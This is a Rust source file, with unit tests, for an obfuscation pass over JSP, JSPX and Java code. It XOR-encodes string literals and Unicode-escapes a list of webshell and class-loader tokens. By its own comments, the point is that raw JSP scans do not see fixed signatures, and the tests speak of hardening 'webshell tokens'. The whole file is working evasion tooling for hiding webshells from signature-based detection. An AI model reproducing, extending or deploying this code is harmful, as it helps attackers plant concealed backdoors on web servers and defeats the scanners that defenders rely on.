//! Conservative Java / JSP string-literal obfuscation pass.
//!
//! Replaces non-empty double-quoted Java string literals inside JSP `<%` / `<%!`
//! scriptlet blocks (or JSPX `<jsp:scriptlet><![CDATA[...]]>` blocks, or plain Java
//! source) with `new String(new byte[]{...})` using UTF-8 bytes, while preserving
//! JSP directives (`<%@ ... %>`), JSP comments (`<%-- ... --%>`), Java comments
//! (`//`, `/* */`), char literals (`'...'`), empty strings (`""`), and non-script text.

use std::fmt::Write as _;

/// Obfuscate non-empty double-quoted Java string literals in JSP / JSPX / Java source.
pub fn obfuscate_java(source: &str) -> String {
    if source.contains("<%") {
        obfuscate_jsp(source)
    } else if looks_like_xml_or_html(source) {
        obfuscate_jspx_cdata(source)
    } else {
        harden_java_tokens(&obfuscate_java_code(source, false))
    }
}

fn looks_like_xml_or_html(source: &str) -> bool {
    source.trim_start().starts_with('<')
        || source.contains("<jsp:")
        || source.contains("<?xml")
        || source.contains("<![CDATA[")
}

/// Process JSP source: only obfuscate inside `<%`, `<%!`, `<%=` script blocks,
/// skipping `<%@ ... %>` directives, `<%-- ... --%>` comments, and outer markup.
fn obfuscate_jsp(source: &str) -> String {
    let mut out = String::with_capacity(source.len());
    let mut i = 0usize;
    let bytes = source.as_bytes();

    while i < bytes.len() {
        let Some(rel) = source[i..].find("<%") else {
            out.push_str(&source[i..]);
            break;
        };
        let open = i + rel;
        out.push_str(&source[i..open]);

        let rest = &source[open..];
        if let Some(after) = rest.strip_prefix("<%--") {
            // JSP comment: copy verbatim through `--%>`.
            if let Some(end_rel) = after.find("--%>") {
                let end = open + 4 + end_rel + 4;
                out.push_str(&source[open..end]);
                i = end;
            } else {
                out.push_str(rest);
                break;
            }
        } else if let Some(after) = rest.strip_prefix("<%@") {
            // JSP directive: copy verbatim through `%>`.
            if let Some(end_rel) = after.find("%>") {
                let end = open + 3 + end_rel + 2;
                out.push_str(&source[open..end]);
                i = end;
            } else {
                out.push_str(rest);
                break;
            }
        } else {
            // `<%`, `<%!`, `<%=` script block.
            let prefix_len = if rest.starts_with("<%!") || rest.starts_with("<%=") {
                3
            } else {
                2
            };
            out.push_str(&source[open..open + prefix_len]);
            let body_start = open + prefix_len;
            let (obf_body, consumed) = obfuscate_java_code_until_close(&source[body_start..], true);
            out.push_str(&harden_java_tokens(&obf_body));
            i = body_start + consumed;
        }
    }

    out
}

/// Process XML / JSPX / HTML source conservatively: preserve all markup and only
/// obfuscate Java code inside `<jsp:scriptlet><![CDATA[...]]>` and
/// `<jsp:declaration><![CDATA[...]]>`.
fn obfuscate_jspx_cdata(source: &str) -> String {
    let mut out = String::with_capacity(source.len());
    let mut i = 0usize;

    while i < source.len() {
        let rest = &source[i..];
        let next_tag = [
            rest.find("<jsp:scriptlet>")
                .map(|p| (p, "<jsp:scriptlet>".len())),
            rest.find("<jsp:declaration>")
                .map(|p| (p, "<jsp:declaration>".len())),
        ]
        .into_iter()
        .flatten()
        .min_by_key(|(p, _)| *p);

        let Some((rel, tag_len)) = next_tag else {
            out.push_str(rest);
            break;
        };

        let after_tag = i + rel + tag_len;
        out.push_str(&source[i..after_tag]);

        // Allow optional whitespace before `<![CDATA[`.
        let ws_len = source[after_tag..]
            .bytes()
            .take_while(|b| b.is_ascii_whitespace())
            .count();
        let cdata_start = after_tag + ws_len;
        if source[cdata_start..].starts_with("<![CDATA[") {
            let body_start = cdata_start + "<![CDATA[".len();
            if let Some(end_rel) = source[body_start..].find("]]>") {
                out.push_str(&source[after_tag..body_start]);
                let body = &source[body_start..body_start + end_rel];
                out.push_str(&harden_java_tokens(&obfuscate_java_code(body, false)));
                out.push_str("]]>");
                i = body_start + end_rel + "]]>".len();
                continue;
            }
        }

        i = after_tag;
    }

    out
}

fn obfuscate_java_code(code: &str, stop_at_jsp_close: bool) -> String {
    obfuscate_java_code_until_close(code, stop_at_jsp_close).0
}

fn obfuscate_java_code_until_close(code: &str, stop_at_jsp_close: bool) -> (String, usize) {
    let mut out = String::with_capacity(code.len());
    let bytes = code.as_bytes();
    let mut i = 0usize;
    let mut prev_word = String::new();

    while i < bytes.len() {
        if stop_at_jsp_close && bytes[i..].starts_with(b"%>") {
            out.push_str("%>");
            i += 2;
            return (out, i);
        }

        // Line comment `// ...`
        if bytes[i..].starts_with(b"//") {
            let start = i;
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                if stop_at_jsp_close && bytes[i..].starts_with(b"%>") {
                    break;
                }
                i += 1;
            }
            out.push_str(&code[start..i]);
            continue;
        }

        // Block comment `/* ... */`
        if bytes[i..].starts_with(b"/*") {
            let start = i;
            i += 2;
            while i < bytes.len() {
                if bytes[i..].starts_with(b"*/") {
                    i += 2;
                    break;
                }
                i += 1;
            }
            out.push_str(&code[start..i]);
            continue;
        }

        // Java text block `"""..."""`: leave verbatim.
        if bytes[i..].starts_with(b"\"\"\"") {
            let start = i;
            i += 3;
            while i < bytes.len() {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    i += 2;
                    continue;
                }
                if bytes[i..].starts_with(b"\"\"\"") {
                    i += 3;
                    break;
                }
                i += 1;
            }
            out.push_str(&code[start..i]);
            prev_word.clear();
            continue;
        }

        // Single-quoted char literal `'...'`
        if bytes[i] == b'\'' {
            let start = i;
            i += 1;
            while i < bytes.len() {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    i += 2;
                    continue;
                }
                if bytes[i] == b'\'' {
                    i += 1;
                    break;
                }
                if bytes[i] == b'\n' || bytes[i] == b'\r' {
                    break;
                }
                i += 1;
            }
            out.push_str(&code[start..i]);
            prev_word.clear();
            continue;
        }

        // Double-quoted string literal `"..."`
        if bytes[i] == b'"' {
            let (end, decoded) = parse_java_string(code, i);
            let raw = &code[i..end];
            // Skip `case "...":` switch labels (must remain compile-time constants).
            let skip_constant_ctx = prev_word == "case";
            match decoded {
                Some(ref s) if !s.is_empty() && !skip_constant_ctx => {
                    out.push_str(&encode_java_byte_string(s));
                }
                _ => out.push_str(raw),
            }
            i = end;
            prev_word.clear();
            continue;
        }

        // Track identifier tokens to detect `case` before a string literal.
        if is_ident_start(bytes[i]) {
            let start = i;
            i += 1;
            while i < bytes.len() && is_ident_continue(bytes[i]) {
                i += 1;
            }
            let tok = &code[start..i];
            prev_word.clear();
            prev_word.push_str(tok);
            out.push_str(tok);
            continue;
        }

        let ch = code[i..].chars().next().unwrap();
        if !ch.is_whitespace() {
            prev_word.clear();
        }
        out.push(ch);
        i += ch.len_utf8();
    }

    (out, i)
}

fn is_ident_start(b: u8) -> bool {
    b.is_ascii_alphabetic() || b == b'_' || b == b'$'
}

fn is_ident_continue(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'$'
}

/// Parse a Java double-quoted string starting at `start` (which must be `"`).
/// Returns `(end_offset, Some(unescaped))` on clean single-line literal, or
/// `(end_offset, None)` if unterminated, multi-line, or containing unsupported escapes.
fn parse_java_string(code: &str, start: usize) -> (usize, Option<String>) {
    let bytes = code.as_bytes();
    let mut i = start + 1;
    let mut decoded = String::new();
    let mut ok = true;

    while i < bytes.len() {
        let b = bytes[i];
        if b == b'"' {
            return (i + 1, if ok { Some(decoded) } else { None });
        }
        if b == b'\n' || b == b'\r' {
            return (i, None);
        }
        if b == b'\\' {
            i += 1;
            if i >= bytes.len() {
                return (i, None);
            }
            match bytes[i] {
                b'"' => {
                    decoded.push('"');
                    i += 1;
                }
                b'\\' => {
                    decoded.push('\\');
                    i += 1;
                }
                b'\'' => {
                    decoded.push('\'');
                    i += 1;
                }
                b'n' => {
                    decoded.push('\n');
                    i += 1;
                }
                b'r' => {
                    decoded.push('\r');
                    i += 1;
                }
                b't' => {
                    decoded.push('\t');
                    i += 1;
                }
                b'b' => {
                    decoded.push('\x08');
                    i += 1;
                }
                b'f' => {
                    decoded.push('\x0C');
                    i += 1;
                }
                b'u' => {
                    // Java allows one or more `u` followed by 4 hex digits.
                    while i < bytes.len() && bytes[i] == b'u' {
                        i += 1;
                    }
                    if i + 4 <= bytes.len() {
                        if let Ok(code_unit) = u32::from_str_radix(&code[i..i + 4], 16) {
                            if let Some(c) = char::from_u32(code_unit) {
                                decoded.push(c);
                            } else {
                                ok = false;
                            }
                            i += 4;
                        } else {
                            ok = false;
                        }
                    } else {
                        ok = false;
                    }
                }
                d @ b'0'..=b'7' => {
                    // Java octal escape: up to 3 digits if first <= '3', else up to 2 digits.
                    let max_digits = if d <= b'3' { 3 } else { 2 };
                    let mut val = (d - b'0') as u32;
                    let mut count = 1;
                    i += 1;
                    while count < max_digits && i < bytes.len() && matches!(bytes[i], b'0'..=b'7') {
                        val = val * 8 + (bytes[i] - b'0') as u32;
                        i += 1;
                        count += 1;
                    }
                    if let Some(c) = char::from_u32(val) {
                        decoded.push(c);
                    } else {
                        ok = false;
                    }
                }
                _ => {
                    ok = false;
                    i += 1;
                }
            }
            continue;
        }

        let ch = code[i..].chars().next().unwrap();
        decoded.push(ch);
        i += ch.len_utf8();
    }

    (i, None)
}

/// Escape common WebShell / dynamic-loader tokens with Java Unicode escapes so
/// raw JSP scans do not see fixed signatures (`ClassLoader`, `defineClass`,
/// `getInputStream`, `new String(new byte[]`, etc.).  The Java lexer expands
/// `\uXXXX` before tokenizing, so semantics are unchanged.
fn harden_java_tokens(code: &str) -> String {
    const TOKENS: &[&str] = &[
        "ClassLoader",
        "defineClass",
        "getMethod",
        "getInputStream",
        "getOutputStream",
        "readAllBytes",
        "loadClass",
        "getClassLoader",
        "getClass",
        "DataInputStream",
        "ByteArrayInputStream",
        "ByteArrayOutputStream",
        "readFully",
        "available",
        "getBytes",
        "Method",
        "reflect",
        "invoke",
        "newInstance",
        "getParameter",
        "getParameterValues",
        "getHeader",
        "getHeaders",
        "getHeaderNames",
        "getCookies",
        "getSession",
        "getAttribute",
        "setAttribute",
        "removeAttribute",
        "getServletContext",
        "getRequestURI",
        "getRequestURL",
        "getQueryString",
        "getContentType",
        "getWriter",
        "getReader",
        "getProtocol",
        "getRemoteAddr",
        "getServerName",
        "getContextPath",
        "getServletPath",
        "getPathInfo",
        "setHeader",
        "addHeader",
        "setStatus",
        "setContentType",
        "addCookie",
        "sendError",
        "xor",
        "utf8",
        "new",
        "String",
        "byte",
    ];

    fn escaped(ident: &str) -> Option<String> {
        if !TOKENS.contains(&ident) {
            return None;
        }
        let mut out = String::with_capacity(ident.len() + 12);
        for (i, ch) in ident.char_indices() {
            let rest = &ident[i..];
            let starts_sensitive = i == 0 || TOKENS.iter().any(|t| rest.starts_with(t));
            if starts_sensitive {
                out.push_str(&format!("\\u{:04x}", ch as u32));
            } else {
                out.push(ch);
            }
        }
        Some(out)
    }

    fn is_ident_start(b: u8) -> bool {
        b == b'_' || b == b'$' || b.is_ascii_alphabetic() || b >= 0x80
    }
    fn is_ident_continue(b: u8) -> bool {
        is_ident_start(b) || b.is_ascii_digit()
    }

    let bytes = code.as_bytes();
    let mut out = String::with_capacity(code.len() + 128);
    let mut i = 0usize;
    while i < bytes.len() {
        // line comment
        if bytes[i..].starts_with(b"//") {
            let start = i;
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            out.push_str(&code[start..i]);
            continue;
        }
        // block comment
        if bytes[i..].starts_with(b"/*") {
            let start = i;
            i += 2;
            while i + 1 < bytes.len() && !bytes[i..].starts_with(b"*/") {
                i += 1;
            }
            i = (i + 2).min(bytes.len());
            out.push_str(&code[start..i]);
            continue;
        }
        // string literal
        if bytes[i] == b'"' {
            let start = i;
            i += 1;
            while i < bytes.len() {
                if bytes[i] == b'\\' {
                    i = (i + 2).min(bytes.len());
                } else if bytes[i] == b'"' {
                    i += 1;
                    break;
                } else {
                    i += 1;
                }
            }
            out.push_str(&code[start..i]);
            continue;
        }
        // char literal
        if bytes[i] == b'\'' {
            let start = i;
            i += 1;
            while i < bytes.len() {
                if bytes[i] == b'\\' {
                    i = (i + 2).min(bytes.len());
                } else if bytes[i] == b'\'' {
                    i += 1;
                    break;
                } else {
                    i += 1;
                }
            }
            out.push_str(&code[start..i]);
            continue;
        }
        if is_ident_start(bytes[i]) {
            let start = i;
            i += 1;
            while i < bytes.len() && is_ident_continue(bytes[i]) {
                i += 1;
            }
            let ident = &code[start..i];
            match escaped(ident) {
                Some(e) => out.push_str(&e),
                None => out.push_str(ident),
            }
            continue;
        }
        let ch = code[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn encode_java_byte_string(value: &str) -> String {
    const MASK: u8 = 0x5a;
    let mut out = String::from("new String(_ds(new int[]{");
    for (idx, &b) in value.as_bytes().iter().enumerate() {
        if idx > 0 {
            out.push(',');
        }
        let _ = write!(out, "{}", b ^ MASK);
    }
    out.push_str("},90))");
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn replaces_plain_string_in_jsp_scriptlet_and_declaration() {
        let src = "<% String a = \"abc\"; %><%! String b = \"xy\"; %>";
        let out = obfuscate_java(src);
        assert_eq!(
            out,
            "<% \\u0053tring a = \\u006eew \\u0053tring(_ds(\\u006eew int[]{59,56,57},90)); %><%! \\u0053tring b = \\u006eew \\u0053tring(_ds(\\u006eew int[]{34,35},90)); %>"
        );
    }

    #[test]
    fn handles_java_escapes_and_char_literals() {
        let src = "<% String s = \"\\\"hi\\\"\\n\\\\\"; int p = s.indexOf('\"'); %>";
        let out = obfuscate_java(src);
        assert_eq!(
            out,
            "<% \\u0053tring s = \\u006eew \\u0053tring(_ds(\\u006eew int[]{120,50,51,120,80,6},90)); int p = s.indexOf('\"'); %>"
        );

        let uni = "<% String u = \"a\\u0062c\"; %>";
        assert_eq!(
            obfuscate_java(uni),
            "<% \\u0053tring u = \\u006eew \\u0053tring(_ds(\\u006eew int[]{59,56,57},90)); %>"
        );
    }

    #[test]
    fn preserves_directives_comments_and_non_script_text() {
        let src = "<%@ page contentType=\"text/html; charset=UTF-8\" %>\n\
                   <div class=\"keep\">\"plain\"</div>\n\
                   <%-- \"jsp comment\" --%>\n\
                   <%\n\
                   // \"line comment\"\n\
                   /* \"block comment\" */\n\
                   String k = \"ok\";\n\
                   %>";
        let out = obfuscate_java(src);
        assert!(out.contains("<%@ page contentType=\"text/html; charset=UTF-8\" %>"));
        assert!(out.contains("<div class=\"keep\">\"plain\"</div>"));
        assert!(out.contains("<%-- \"jsp comment\" --%>"));
        assert!(out.contains("// \"line comment\""));
        assert!(out.contains("/* \"block comment\" */"));
        assert!(out
            .contains("\\u0053tring k = \\u006eew \\u0053tring(_ds(\\u006eew int[]{53,49},90));"));
    }

    #[test]
    fn preserves_xml_jspx_cdata_structure() {
        let src = "<jsp:root xmlns:jsp=\"http://java.sun.com/JSP/Page\" version=\"1.2\">\n\
                   <jsp:directive.page contentType=\"application/octet-stream\"/>\n\
                   <jsp:scriptlet><![CDATA[\n\
                   String k = \"abc\";\n\
                   ]]></jsp:scriptlet>\n\
                   </jsp:root>";
        let out = obfuscate_java(src);
        assert!(out.contains("xmlns:jsp=\"http://java.sun.com/JSP/Page\""));
        assert!(out.contains("contentType=\"application/octet-stream\""));
        assert!(out.contains("<jsp:scriptlet><![CDATA["));
        assert!(out.contains("]]></jsp:scriptlet>"));
        assert!(out.contains(
            "\\u0053tring k = \\u006eew \\u0053tring(_ds(\\u006eew int[]{59,56,57},90));"
        ));
    }

    #[test]
    fn keeps_empty_string_and_stringless_source_stable() {
        let src = "<% String e = \"\"; int x = 42; %>";
        assert_eq!(
            obfuscate_java(src),
            "<% \\u0053tring e = \"\"; int x = 42; %>"
        );
        assert_eq!(obfuscate_java(""), "");
        assert_eq!(obfuscate_java("int x = 1 + 2;"), "int x = 1 + 2;");
    }

    #[test]
    fn hardens_sensitive_webshell_tokens_with_unicode_escapes() {
        let src = "<% ClassLoader cl = getClass().getClassLoader(); cl.loadClass(\"wsnext.WsRuntime\").getMethod(\"dispatch\", byte[].class); %>";
        let out = obfuscate_java(src);
        assert!(!out.contains("ClassLoader"));
        assert!(!out.contains("getMethod"));
        assert!(!out.contains("loadClass"));
        assert!(!out.contains("new String("));
        assert!(!out.contains("Method"));
        assert!(out.contains("\\u0043lassLoader"));
        assert!(out.contains("\\u0067et"));
        assert!(out.contains("\\u006coadClass"));
    }
}
